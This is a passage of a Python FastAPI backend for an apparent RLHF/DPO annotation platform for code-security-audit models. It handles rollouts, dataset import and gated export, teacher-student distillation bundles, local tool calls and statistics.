    user_prompt = payload.prompt
    if payload.context_code.strip():
        user_prompt += f"\n\n```{payload.language}\n{payload.context_code}\n```"
    try:
        resp_a, resp_b = await run_openai_rollout(
            endpoint=payload.endpoint,
            model=payload.model,
            system_prompt=sys_prompt,
            user_prompt=user_prompt,
            api_key=payload.api_key,
            temperature_a=payload.temperature_a,
            temperature_b=payload.temperature_b,
            max_tokens=payload.max_tokens,
        )
    except Exception as exc:
        raise HTTPException(502, f"Rollout endpoint error: {exc}") from exc

    task_id = f"bba-rollout-{uuid.uuid4().hex[:10]}"
    insert_tasks([{
        "task_id": task_id,
        "task_type": payload.task_type,
        "title": payload.title,
        "rule_id": payload.rule_id,
        "language": payload.language,
        "source_origin": f"rollout:{payload.model}",
        "prompt": payload.prompt,
        "context_code": payload.context_code,
        "response_a": resp_a,
        "response_b": resp_b,
        "model_a": f"{payload.model}@t={payload.temperature_a}",
        "model_b": f"{payload.model}@t={payload.temperature_b}",
    }])
    return {"ok": True, "task_id": task_id}


@router.post("/import/project-seeds")
def import_project_seeds(include_research: bool = Query(default=True)) -> dict[str, Any]:
    seeds = _curated_project_seeds()
    if include_research:
        seeds.extend(_import_from_research_files())
    res = insert_tasks(seeds)
    return {"ok": True, "source_count": len(seeds), **res}


@router.post("/import/jsonl")
def import_jsonl(payload: JsonlImportRequest) -> dict[str, Any]:
    tasks: list[dict[str, Any]] = []
    for idx, line in enumerate(payload.content.splitlines(), start=1):
        stripped = line.strip()
        if not stripped:
            continue
        try:
            obj = json.loads(stripped)
        except ValueError as exc:
            raise HTTPException(400, f"Invalid JSON on line {idx}: {exc}") from exc
        if not isinstance(obj, dict):
            raise HTTPException(400, f"Line {idx} must be a JSON object")
        prompt = obj.get("prompt") or obj.get("instruction") or ""
        resp_a = obj.get("response_a") or obj.get("chosen") or ""
        resp_b = obj.get("response_b") or obj.get("rejected") or ""
        if not prompt or not resp_a or not resp_b:
            raise HTTPException(400, f"Line {idx} missing required fields (prompt, response_a/chosen, response_b/rejected)")
        tasks.append({
            "task_id": obj.get("task_id"),
            "task_type": obj.get("task_type") or payload.default_task_type,
            "title": obj.get("title") or prompt[:70],
            "rule_id": obj.get("rule_id") or "SEC-LOGIC-007",
            "language": obj.get("language") or "python",
            "source_origin": obj.get("source_origin") or "jsonl_import",
            "split": obj.get("split") or "auto",
            "group_key": obj.get("group_key") or "",
            "messages": obj.get("messages") or [],
            "prompt": prompt,
            "context_code": obj.get("context_code") or obj.get("code") or "",
            "cpg_evidence": obj.get("cpg_evidence") or {},
            "response_a": resp_a,
            "response_b": resp_b,
            "model_a": obj.get("model_a") or "Model-A",
            "model_b": obj.get("model_b") or "Model-B",
        })
    res = insert_tasks(tasks)
    return {"ok": True, **res}


def _fetch_joined_rows(dedup: bool = True) -> list[dict[str, Any]]:
    with db_session(_active_db_override()) as session:
        pairs = (
            session.query(RLHFAnnotation, RLHFTask)
            .join(RLHFTask, RLHFAnnotation.task_id == RLHFTask.task_id)
            .order_by(RLHFAnnotation.created_at.asc())
            .all()
        )
        if dedup:
            latest_by_task: dict[str, tuple[RLHFAnnotation, RLHFTask]] = {}
            for ann, task in pairs:
                latest_by_task[task.task_id] = (ann, task)
            items = list(latest_by_task.values())
        else:
            items = pairs

        result: list[dict[str, Any]] = []
        for ann, task in items:
            result.append({
                **_task_to_dict(task),
                "annotation_id": ann.annotation_id,
                "annotator": ann.annotator,
                "preference": ann.preference,
                "margin": ann.margin,
                "chosen_text": ann.chosen_text,
                "rejected_text": ann.rejected_text,
                "gold_override": ann.gold_override,
                "reward_a": ann.reward_a,
                "reward_b": ann.reward_b,
                "dimensions": ann.dimensions or {},
                "step_rewards": ann.step_rewards or {},
                "verified_rule_id": ann.verified_rule_id,
                "critique": ann.critique,
                "hallucination_flag": bool(ann.hallucination_flag),
                "record_sha256": ann.record_sha256,
            })
        return result


def _evaluate_sft_candidate(
    row: dict[str, Any],
    min_sft_reward: float = 3.5,
    strict_gate: bool = True,
) -> tuple[Optional[str], Optional[str]]:
    """Return (best_text, rejection_reason) after applying hallucination, reward, and RLVR gates."""
    has_gold = bool((row.get("gold_override") or "").strip())
    best = (row.get("gold_override") or "").strip() or (row.get("chosen_text") or "").strip()
    if not best and row.get("preference") == "TIE_BOTH_GOOD":
        best = (row.get("response_a") or "").strip()
    if not best:
        return None, "empty"

    if not strict_gate or has_gold:
        return best, None

    if row.get("hallucination_flag"):
        return None, "hallucination"

    pref = row.get("preference")
    chosen_reward = float(row.get("reward_b") or 0.0) if pref == "B_BETTER" else float(row.get("reward_a") or 0.0)
    if chosen_reward < min_sft_reward:
        return None, "low_reward"

    ver = verify_candidate_output(
        best,
        row["task_type"],
        row.get("verified_rule_id") or row["rule_id"],
        row.get("language", "python"),
    )
    if not ver["passed"]:
        return None, "verifier_failed"

    return best, None


def _build_export_records(
    rows: list[dict[str, Any]],
    format: str,
    task_type: Optional[str] = None,
    split: Optional[str] = None,
    min_margin: int = 1,
    include_system_prompt: bool = True,
    strict_sft_gate: bool = True,
    min_sft_reward: float = 3.5,
    gate_stats: Optional[dict[str, int]] = None,
) -> list[dict[str, Any]]:
    records: list[dict[str, Any]] = []
    if gate_stats is not None:
        gate_stats.update({
            "kept": 0,
            "filtered_empty": 0,
            "filtered_hallucination": 0,
            "filtered_low_reward": 0,
            "filtered_verifier_failed": 0,
        })
    for row in rows:
        if task_type and task_type != "all" and row["task_type"] != task_type:
            continue
        row_split = assign_group_split(row.get("group_key") or row["task_id"], row.get("split"))
        if split and split != "all" and row_split != split:
            continue
        if int(row.get("margin", 1)) < min_margin:
            continue

        sys_prompt = SYSTEM_PROMPTS.get(row["task_type"], SYSTEM_PROMPTS["audit_reasoning"])
        full_prompt = row["prompt"]
        if row["context_code"]:
            full_prompt += f"\n\n```{row['language']}\n{row['context_code']}\n```"
        user_prompt = f"[System]\n{sys_prompt}\n\n{full_prompt}" if include_system_prompt else full_prompt

        if format == "dpo":
            if not row["chosen_text"] or not row["rejected_text"]:
                continue
            records.append({
                "task_id": row["task_id"],
                "split": row_split,
                "task_type": row["task_type"],
                "rule_id": row["verified_rule_id"] or row["rule_id"],
                "prompt": user_prompt,
                "chosen": row["chosen_text"],
                "rejected": row["rejected_text"],
                "margin": row["margin"],
                "preference": row["preference"],
                "metadata": {
                    "annotator": row["annotator"],
                    "model_a": row["model_a"],
                    "model_b": row["model_b"],
                    "hallucination_flag": bool(row["hallucination_flag"]),
                    "record_sha256": row["record_sha256"],
                },
            })
        elif format == "llamafactory_dpo":
            if not row["chosen_text"] or not row["rejected_text"]:
                continue
            convs = row.get("messages") or [{"from": "human", "value": full_prompt}]
            records.append({
                "conversations": convs,
                "system": sys_prompt if include_system_prompt else "",
                "chosen_msg": {"from": "gpt", "value": row["chosen_text"]},
                "rejected_msg": {"from": "gpt", "value": row["rejected_text"]},
                "split": row_split,
                "rule_id": row["verified_rule_id"] or row["rule_id"],
            })
        elif format == "rlhf_reward":
            dims = row.get("dimensions") or {}
            for side, resp, reward, model_name in (
                ("A", row["response_a"], row["reward_a"], row["model_a"]),
                ("B", row["response_b"], row["reward_b"], row["model_b"]),
            ):
                records.append({
                    "task_id": row["task_id"],
                    "split": row_split,
                    "side": side,
                    "model": model_name,
                    "task_type": row["task_type"],
                    "rule_id": row["verified_rule_id"] or row["rule_id"],
                    "prompt": user_prompt,
                    "response": resp,
                    "reward": reward,
                    "dimensions": dims.get(side, {}),
                    "critique": row["critique"],
                    "record_sha256": row["record_sha256"],
                })
        elif format in ("sft", "qwen3_distill_sft"):
            best, reason = _evaluate_sft_candidate(row, min_sft_reward=min_sft_reward, strict_gate=strict_sft_gate)
            if not best:
                if gate_stats is not None and reason:
                    key = f"filtered_{reason}"
                    gate_stats[key] = gate_stats.get(key, 0) + 1
                continue
            if gate_stats is not None:
                gate_stats["kept"] += 1
            if format == "qwen3_distill_sft":
                best = format_qwen3_distill_assistant(
                    best,
                    critique=row.get("critique", ""),
                    cpg_evidence=row.get("cpg_evidence"),
                )
            base_msgs = row.get("messages") or []
            if base_msgs:
                messages = ([{"role": "system", "content": sys_prompt}] if include_system_prompt else []) + base_msgs + [{"role": "assistant", "content": best}]
            else:
                messages = []
                if include_system_prompt:
                    messages.append({"role": "system", "content": sys_prompt})
                messages.append({"role": "user", "content": full_prompt})
                messages.append({"role": "assistant", "content": best})
            records.append({
                "task_id": row["task_id"],
                "split": row_split,
                "task_type": row["task_type"],
                "rule_id": row["verified_rule_id"] or row["rule_id"],
                "messages": messages,
                "record_sha256": row["record_sha256"],
            })
    return records


@router.get("/qa")
def get_posttrain_qa(max_seq_len: int = Query(default=4096, ge=512, le=32768)) -> dict[str, Any]:
    rows = _fetch_joined_rows(dedup=True)
    dpo_records = _build_export_records(rows, format="dpo")
    qa = compute_dataset_qa(dpo_records, max_seq_len=max_seq_len)
    split_counts: dict[str, int] = {"train": 0, "val": 0, "holdout": 0}
    for rec in dpo_records:
        sp = rec.get("split", "train")
        split_counts[sp] = split_counts.get(sp, 0) + 1
    qa["split_counts"] = split_counts
    return qa


@router.get("/iaa")
def get_iaa_report() -> dict[str, Any]:
    with db_session(_active_db_override()) as session:
        anns = session.query(RLHFAnnotation).order_by(RLHFAnnotation.created_at.asc()).all()
        rows = [_ann_to_dict(a) for a in anns]
    return compute_iaa(rows)


@router.get("/snapshots")
def list_snapshots() -> dict[str, Any]:
    with db_session(_active_db_override()) as session:
        snaps = session.query(RLHFDatasetSnapshot).order_by(desc(RLHFDatasetSnapshot.created_at)).all()
        return {
            "snapshots": [
                {
                    "snapshot_id": s.snapshot_id,
                    "name": s.name,
                    "format": s.format,
                    "split": s.split,
                    "record_count": s.record_count,
                    "dataset_sha256": s.dataset_sha256,
                    "qa_summary": s.qa_summary or {},
                    "created_at": s.created_at.isoformat() if s.created_at else "",
                }
                for s in snaps
            ]
        }


@router.post("/snapshots")
def create_snapshot(payload: SnapshotCreate) -> dict[str, Any]:
    rows = _fetch_joined_rows(dedup=True)
    records = _build_export_records(rows, format=payload.format, split=payload.split, min_margin=payload.min_margin)
    jsonl_text = "\n".join(json.dumps(item, ensure_ascii=False) for item in records)
    checksum = hashlib.sha256(jsonl_text.encode("utf-8")).hexdigest()
    qa = compute_dataset_qa(records) if payload.format == "dpo" else {"total_records": len(records)}
    snap_id = f"snap-{uuid.uuid4().hex[:10]}"
    with db_session(_active_db_override()) as session:
        if session.query(RLHFDatasetSnapshot).filter(RLHFDatasetSnapshot.name == payload.name).first():
            raise HTTPException(409, f"Snapshot '{payload.name}' already exists")
        session.add(
            RLHFDatasetSnapshot(
                snapshot_id=snap_id,
                name=payload.name,
                format=payload.format,
                split=payload.split,
                record_count=len(records),
                dataset_sha256=checksum,
                qa_summary=qa,
                created_at=_utc_now(),
            )
        )
    return {
        "ok": True,
        "snapshot_id": snap_id,
        "name": payload.name,
        "record_count": len(records),
        "dataset_sha256": checksum,
    }


@router.get("/export")
def export_dataset(
    format: Literal["dpo", "llamafactory_dpo", "rlhf_reward", "sft", "qwen3_distill_sft"] = Query(default="dpo"),
    file_format: Literal["jsonl", "parquet"] = Query(default="jsonl"),
    task_type: Optional[str] = Query(default=None),
    split: Optional[str] = Query(default=None),
    min_margin: int = Query(default=1, ge=1, le=3),
    dedup: bool = Query(default=True),
    include_system_prompt: bool = Query(default=True),
    strict_sft_gate: bool = Query(default=True),
    min_sft_reward: float = Query(default=3.5, ge=0.0, le=5.0),
    download: bool = Query(default=False),
) -> Any:
    rows = _fetch_joined_rows(dedup=dedup)
    gate_stats: dict[str, int] = {}
    records = _build_export_records(
        rows,
        format=format,
        task_type=task_type,
        split=split,
        min_margin=min_margin,
        include_system_prompt=include_system_prompt,
        strict_sft_gate=strict_sft_gate,
        min_sft_reward=min_sft_reward,
        gate_stats=gate_stats if format in ("sft", "qwen3_distill_sft") else None,
    )

    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    if file_format == "parquet" and download:
        pq_bytes = export_parquet_bytes(records)
        checksum = hashlib.sha256(pq_bytes).hexdigest()
        filename = f"blackboxanalyze_{format}_{stamp}.parquet"
        return Response(
            content=pq_bytes,
            media_type="application/octet-stream",
            headers={
                "Content-Disposition": f'attachment; filename="{filename}"',
                "X-Dataset-SHA256": checksum,
            },
        )

    jsonl_text = "\n".join(json.dumps(item, ensure_ascii=False) for item in records)
    checksum = hashlib.sha256(jsonl_text.encode("utf-8")).hexdigest()
    filename = f"blackboxanalyze_{format}_{stamp}.jsonl"

    if download:
        return PlainTextResponse(
            content=jsonl_text,
            media_type="application/x-ndjson",
            headers={
                "Content-Disposition": f'attachment; filename="{filename}"',
                "X-Dataset-SHA256": checksum,
            },
        )

    return {
        "format": format,
        "file_format": file_format,
        "count": len(records),
        "dataset_sha256": checksum,
        "qa": compute_dataset_qa(records) if format == "dpo" else None,
        "sft_gate_stats": gate_stats if format in ("sft", "qwen3_distill_sft") else None,
        "llamafactory_dataset_info": build_llamafactory_dataset_info(f"blackboxanalyze_{format}", format, filename),
        "preview": records[:20],
        "jsonl": jsonl_text,
    }


@router.post("/distill/rollout")
async def distill_teacher_student_rollout(payload: DistillRolloutRequest) -> dict[str, Any]:
    """Sample Teacher (DeepSeek) vs Student (Qwen3-8B) on the same prompt for distillation."""
    sys_prompt = SYSTEM_PROMPTS.get(payload.task_type, SYSTEM_PROMPTS["audit_reasoning"])
    user_prompt = payload.prompt
    if payload.context_code.strip():
        user_prompt += f"\n\n```{payload.language}\n{payload.context_code}\n```"
    try:
        teacher_out, student_out = await run_teacher_student_rollout(
            teacher_endpoint=payload.teacher_endpoint,
            teacher_model=payload.teacher_model,
            student_endpoint=payload.student_endpoint,
            student_model=payload.student_model,
            system_prompt=sys_prompt,
            user_prompt=user_prompt,
            teacher_api_key=payload.teacher_api_key,
            student_api_key=payload.student_api_key,
            max_tokens=payload.max_tokens,
        )
    except Exception as exc:
        raise HTTPException(502, f"Distill rollout error: {exc}") from exc

    task_id = f"bba-distill-{uuid.uuid4().hex[:10]}"
    insert_tasks([{
        "task_id": task_id,
        "task_type": payload.task_type,
        "title": f"[Distill] {payload.title}",
        "rule_id": payload.rule_id,
        "language": payload.language,
        "source_origin": f"distill:{payload.teacher_model}->{payload.student_model}",
        "prompt": payload.prompt,
        "context_code": payload.context_code,
        "response_a": teacher_out,
        "response_b": student_out,
        "model_a": f"Teacher:{payload.teacher_model}",
        "model_b": f"Student:{payload.student_model}",
    }])
    ver_a = verify_candidate_output(teacher_out, payload.task_type, payload.rule_id, payload.language)
    ver_b = verify_candidate_output(student_out, payload.task_type, payload.rule_id, payload.language)
    return {"ok": True, "task_id": task_id, "verifier": {"teacher": ver_a, "student": ver_b}}


@router.post("/distill/export-bundle")
def export_qwen3_distill_bundle(payload: DistillBundleRequest) -> dict[str, Any]:
    """Export a complete DeepSeek -> Qwen3-8B distillation bundle (SFT + DPO + LLaMA-Factory configs)."""
    rows = _fetch_joined_rows(dedup=True)
    sft_fmt = "qwen3_distill_sft" if payload.include_think else "sft"
    sft_gate_train: dict[str, int] = {}
    sft_gate_val: dict[str, int] = {}
    sft_train = _build_export_records(rows, format=sft_fmt, split="train", min_margin=payload.min_margin, gate_stats=sft_gate_train)
    sft_val = _build_export_records(rows, format=sft_fmt, split="val", min_margin=payload.min_margin, gate_stats=sft_gate_val)
    dpo_train = _build_export_records(rows, format="llamafactory_dpo", split="train", min_margin=payload.min_margin)
    dpo_val = _build_export_records(rows, format="llamafactory_dpo", split="val", min_margin=payload.min_margin)

    # Ensure val is non-empty when train has enough samples so LLaMA-Factory eval_dataset never fails
    if not sft_val and len(sft_train) >= 4:
        val_n = max(1, len(sft_train) // 8)
        sft_val = sft_train[-val_n:]
        sft_train = sft_train[:-val_n]
    if not dpo_val and len(dpo_train) >= 4:
        val_n = max(1, len(dpo_train) // 8)
        dpo_val = dpo_train[-val_n:]
        dpo_train = dpo_train[:-val_n]

    # Fallback: if val is empty because dataset is small, put all train in train and keep val empty
    safe_name = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in payload.bundle_name)
    out_dir = BASE_DIR / "artifacts" / "distill_qwen3" / safe_name
    out_dir.mkdir(parents=True, exist_ok=True)

    def _write_jsonl(path: Path, recs: list[dict[str, Any]]) -> str:
        txt = "\n".join(json.dumps(r, ensure_ascii=False) for r in recs)
        path.write_text(txt, encoding="utf-8")
        return hashlib.sha256(txt.encode("utf-8")).hexdigest()

    configs = build_qwen3_llamafactory_configs(payload.student_model_path)
    (out_dir / "dataset_info.json").write_text(
        json.dumps(configs["dataset_info"], ensure_ascii=False, indent=2), encoding="utf-8"
    )
    (out_dir / "qwen3_8_27b_lora_sft.yaml").write_text(configs["sft_yaml"], encoding="utf-8")
    (out_dir / "qwen3_8_27b_lora_dpo.yaml").write_text(configs["dpo_yaml"], encoding="utf-8")

    manifest = {
        "bundle_name": safe_name,
        "student_model_path": payload.student_model_path,
        "include_think": payload.include_think,
        "counts": {
            "train_sft": len(sft_train),
            "val_sft": len(sft_val),
            "train_dpo": len(dpo_train),
            "val_dpo": len(dpo_val),
        },
        "sft_quality_gate": {"train": sft_gate_train, "val": sft_gate_val},
        "sha256": {
            "train_sft.jsonl": _write_jsonl(out_dir / "train_sft.jsonl", sft_train),
            "val_sft.jsonl": _write_jsonl(out_dir / "val_sft.jsonl", sft_val),
            "train_dpo.jsonl": _write_jsonl(out_dir / "train_dpo.jsonl", dpo_train),
            "val_dpo.jsonl": _write_jsonl(out_dir / "val_dpo.jsonl", dpo_val),
        },
        "created_at": _utc_now().isoformat(),
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")

    return {"ok": True, "output_dir": str(out_dir), "manifest": manifest}


@router.get("/tools")
def list_project_skills() -> dict[str, Any]:
    """List BlackBoxAnalyze domain tools/skills available for UI invocation & trajectory recording."""
    return {"skills": PROJECT_SKILLS, "default_bridge": "http://127.0.0.1:8861/execute_tool"}


@router.post("/tools/execute")
async def execute_project_skill(payload: ToolExecuteRequest) -> dict[str, Any]:
    """Invoke a BlackBoxAnalyze skill/tool via Local Bridge (:8861) or in-process fallback,
    and optionally record the tool_call + observation into the task's multi-turn trajectory.
    """
    import httpx

    with db_session(_active_db_override()) as session:
        task = session.get(RLHFTask, payload.task_id)
        if not task:
            raise HTTPException(404, "Task not found")
        t = _task_to_dict(task)

    tool_args: dict[str, Any] = {
        "code": t["context_code"] or t["prompt"],
        "language": t["language"],
        "rule_id": t["rule_id"],
        "prompt": t["prompt"],
    }

    source = "local_bridge_8861"
    tool_output: Any = None
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            resp = await client.post(
                payload.bridge_url,
                json={"tool_name": payload.tool_name, "arguments": tool_args},
            )
            resp.raise_for_status()
            tool_output = resp.json()
    except Exception:
        # Fallback 1: try in-process DomainAIToolDispatcher
        try:
            from app.agent_bridge import DomainAIToolDispatcher

            dispatcher = DomainAIToolDispatcher()
            tool_output = dispatcher.dispatch(payload.tool_name, tool_args)
            source = "in_process_dispatcher"
        except Exception as exc:
            # Fallback 2: deterministic RLVR analysis on task context
            ver_a = verify_candidate_output(t["response_a"], t["task_type"], t["rule_id"], t["language"])
            tool_output = {
                "skill": payload.tool_name,
                "mode": "offline_rlvr_fallback",
                "rule_id": t["rule_id"],
                "language": t["language"],
                "cpg_evidence": t["cpg_evidence"],
                "candidate_a_verification": ver_a,
                "note": f"Local bridge (:8861) offline ({exc}); returned local UCPG/RLVR evidence.",
            }
            source = "offline_rlvr_fallback"

    if payload.attach_to_trajectory:
        with db_session(_active_db_override()) as session:
            task = session.get(RLHFTask, payload.task_id)
            if task:
                msgs = list(task.messages or [])
                if not msgs:
                    full_p = t["prompt"] + (f"\n\n```{t['language']}\n{t['context_code']}\n```" if t["context_code"] else "")
                    msgs.append({"role": "user", "content": full_p})
                msgs.append({
                    "role": "assistant",
                    "content": f"[Tool Call] `{payload.tool_name}`({json.dumps({'rule_id': t['rule_id'], 'language': t['language']}, ensure_ascii=False)})",
                })
                msgs.append({
                    "role": "tool",
                    "content": json.dumps(tool_output, ensure_ascii=False)[:2000],
                })
                task.messages = msgs
                ev = dict(task.cpg_evidence or {})
                ev[f"skill_{payload.tool_name}"] = tool_output
                task.cpg_evidence = ev
                task.updated_at = _utc_now()

    return {
        "ok": True,
        "task_id": payload.task_id,
        "tool_name": payload.tool_name,
        "source": source,
        "result": tool_output,
    }


@router.get("/stats")
def get_stats() -> dict[str, Any]:
    with db_session(_active_db_override()) as session:
        total_tasks = session.query(func.count(RLHFTask.task_id)).scalar() or 0
        annotated_tasks = session.query(func.count(RLHFTask.task_id)).filter(RLHFTask.status == "annotated").scalar() or 0
        total_anns = session.query(func.count(RLHFAnnotation.annotation_id)).scalar() or 0

        all_tasks = session.query(RLHFTask.task_type, RLHFTask.status, RLHFTask.rule_id).all()
        type_map: dict[str, dict[str, int]] = {}
        rule_map: dict[str, int] = {}
        for tt, st, rid in all_tasks:
            type_map.setdefault(tt, {"total": 0, "annotated": 0})
            type_map[tt]["total"] += 1
            if st == "annotated":
                type_map[tt]["annotated"] += 1
            rule_map[rid] = rule_map.get(rid, 0) + 1

        by_type = [{"task_type": k, **v} for k, v in type_map.items()]
        by_rule = [{"rule_id": k, "count": v} for k, v in sorted(rule_map.items(), key=lambda x: -x[1])[:15]]

        anns = session.query(RLHFAnnotation, RLHFTask.model_a, RLHFTask.model_b).join(
            RLHFTask, RLHFAnnotation.task_id == RLHFTask.task_id
        ).all()

        prefs: dict[str, int] = {}
        sum_a = 0.0
        sum_b = 0.0
        hallucinations = 0
        model_wins: dict[str, dict[str, int]] = {}
        for ann, ma, mb in anns:
            prefs[ann.preference] = prefs.get(ann.preference, 0) + 1
            sum_a += float(ann.reward_a or 0.0)
            sum_b += float(ann.reward_b or 0.0)
            if ann.hallucination_flag:
                hallucinations += 1
            for m in (ma, mb):
                model_wins.setdefault(m, {"wins": 0, "losses": 0, "ties": 0})
            if ann.preference == "A_BETTER":
                model_wins[ma]["wins"] += 1
                model_wins[mb]["losses"] += 1
            elif ann.preference == "B_BETTER":
                model_wins[mb]["wins"] += 1
                model_wins[ma]["losses"] += 1
            elif ann.preference == "TIE_BOTH_GOOD":
                model_wins[ma]["ties"] += 1
                model_wins[mb]["ties"] += 1

    n_anns = len(anns)
    return {
        "total_tasks": total_tasks,
        "annotated_tasks": annotated_tasks,
        "pending_tasks": max(0, total_tasks - annotated_tasks),
        "total_annotations": total_anns,
        "completion_rate": round((annotated_tasks / total_tasks) * 100, 1) if total_tasks else 0.0,
        "by_task_type": by_type,
        "by_rule_id": by_rule,
        "preference_distribution": prefs,
        "avg_reward_a": round(sum_a / n_anns, 2) if n_anns else 0.0,
        "avg_reward_b": round(sum_b / n_anns, 2) if n_anns else 0.0,
        "hallucination_reports": hallucinations,
        "model_leaderboard": model_wins,
    }


def create_standalone_app() -> FastAPI:
    """Create a standalone FastAPI app for running the DPO & RLHF platform independently."""
    standalone = FastAPI(title="BlackBoxAnalyze DPO & RLHF Annotation Platform", version="2.0.0")
    standalone.add_middleware(
        CORSMiddleware,
        allow_origins=["http://127.0.0.1:3100", "http://localhost:3100", "http://127.0.0.1:3000", "http://localhost:3000", "*"],
        allow_credentials=True,
        allow_methods=["*"],
        allow_headers=["*"],
    )
    standalone.include_router(router)
    if WEB_RLHF_DIR.exists():
        standalone.mount("/rlhf/assets", StaticFiles(directory=WEB_RLHF_DIR), name="rlhf-assets")
    if (WEB_RLHF_NEXT_OUT / "index.html").exists():
        next_assets = WEB_RLHF_NEXT_OUT / "_next"
        if next_assets.exists():
            standalone.mount("/_next", StaticFiles(directory=next_assets), name="rlhf-next-assets")

        @standalone.get("/")
        @standalone.get("/rlhf")
        def serve_next_index() -> FileResponse:
            return FileResponse(WEB_RLHF_NEXT_OUT / "index.html")
    elif WEB_RLHF_DIR.exists():

        @standalone.get("/")
        @standalone.get("/rlhf")
        def serve_index() -> FileResponse:
            return FileResponse(WEB_RLHF_DIR / "index.html")

    return standalone


def _serve_with_stdlib_http(app: FastAPI, host: str, port: int) -> None:
    """Zero-uvicorn fallback for packaged .exe Python runtimes (uses FastAPI TestClient)."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import threading
    from fastapi.testclient import TestClient

    lock = threading.Lock()
    with TestClient(app) as client:
        class _Handler(BaseHTTPRequestHandler):
            def _forward(self, method: str) -> None:
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if length > 0 else b""
                fwd_headers = {k: v for k, v in self.headers.items() if k.lower() not in ("host", "content-length")}
                with lock:
                    resp = client.request(method, self.path, content=body, headers=fwd_headers)
                self.send_response(resp.status_code)
                for k, v in resp.headers.items():
                    if k.lower() in ("transfer-encoding", "content-encoding", "content-length"):
                        continue
                    self.send_header(k, v)
                content = resp.content
                self.send_header("Content-Length", str(len(content)))
                self.end_headers()
                self.wfile.write(content)

            def do_GET(self) -> None:
                self._forward("GET")

            def do_POST(self) -> None:
                self._forward("POST")

            def do_DELETE(self) -> None:
                self._forward("DELETE")

            def do_OPTIONS(self) -> None:
                self._forward("OPTIONS")

            def log_message(self, format: str, *args: Any) -> None:
                return

        server = ThreadingHTTPServer((host, port), _Handler)
        server.serve_forever()


def run_server(port: int = 8870, host: str = "127.0.0.1") -> None:
    """Initialize DB and serve the RLHF platform (uvicorn with stdlib HTTP fallback)."""
    init_db()
    app_instance = create_standalone_app()
    try:
        import uvicorn
        uvicorn.run(app_instance, host=host, port=port)
    except ImportError:
        _serve_with_stdlib_http(app_instance, host, port)


if __name__ == "__main__":
    import sys

    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8870
    run_server(port=port)
